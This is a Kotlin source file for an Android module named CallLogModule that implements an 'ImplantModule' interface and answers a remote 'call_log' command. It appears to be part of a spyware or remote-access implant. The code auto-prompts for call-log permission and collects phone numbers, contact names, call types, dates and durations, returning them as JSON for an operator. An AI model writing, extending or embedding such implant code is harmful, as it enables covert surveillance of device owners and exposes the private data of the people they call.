package com.platform.agent.modules

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.provider.CallLog
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject

object CallLogModule : ImplantModule {
    override val commandName = "call_log"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val autoPrompt = params.optBoolean("auto_prompt_permission", true)
        ModulePermissions.requireReadCallLog(context, autoPrompt = autoPrompt) {
            try { execute(context, params) } catch (_: Exception) {}
        }?.let { return it }

        val limit = params.optInt("limit", 100).coerceIn(1, 1000)
        val sinceMs = params.optLong("since_ms", 0L).coerceAtLeast(0L)
        val selection = if (sinceMs > 0L) "${CallLog.Calls.DATE} >= ?" else null
        val selectionArgs = if (sinceMs > 0L) arrayOf(sinceMs.toString()) else null
        val entries = JSONArray()

        return try {
            context.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls._ID,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION
                ),
                selection,
                selectionArgs,
                "${CallLog.Calls.DATE} DESC"
            )?.use { cursor ->
                val idIdx = cursor.getColumnIndex(CallLog.Calls._ID)
                val numIdx = cursor.getColumnIndex(CallLog.Calls.NUMBER)
                val nameIdx = cursor.getColumnIndex(CallLog.Calls.CACHED_NAME)
                val typeIdx = cursor.getColumnIndex(CallLog.Calls.TYPE)
                val dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE)
                val durIdx = cursor.getColumnIndex(CallLog.Calls.DURATION)

                var count = 0
                while (cursor.moveToNext() && count < limit) {
                    val callType = if (typeIdx >= 0) cursor.getInt(typeIdx) else 0
                    entries.put(
                        JSONObject()
                            .put("id", if (idIdx >= 0) cursor.getLong(idIdx) else -1L)
                            .put("number", if (numIdx >= 0) cursor.getString(numIdx) ?: "" else "")
                            .put("name", if (nameIdx >= 0) cursor.getString(nameIdx) ?: "" else "")
                            .put("type", callType)
                            .put("type_label", callTypeLabel(callType))
                            .put("date", if (dateIdx >= 0) cursor.getLong(dateIdx) else 0L)
                            .put("duration_sec", if (durIdx >= 0) cursor.getLong(durIdx) else 0L)
                    )
                    count += 1
                }
            } ?: return JSONObject().put("ok", false).put("error", "call_log_cursor_null")

            JSONObject()
                .put("ok", true)
                .put("count", entries.length())
                .put("calls", entries)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "security_exception: ${ex.message ?: "call_log_denied"}")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "call_log_failed")
        }
    }

    private fun callTypeLabel(type: Int): String = when (type) {
        CallLog.Calls.INCOMING_TYPE -> "incoming"
        CallLog.Calls.OUTGOING_TYPE -> "outgoing"
        CallLog.Calls.MISSED_TYPE -> "missed"
        CallLog.Calls.VOICEMAIL_TYPE -> "voicemail"
        CallLog.Calls.REJECTED_TYPE -> "rejected"
        CallLog.Calls.BLOCKED_TYPE -> "blocked"
        CallLog.Calls.ANSWERED_EXTERNALLY_TYPE -> "answered_externally"
        else -> "unknown"
    }
}
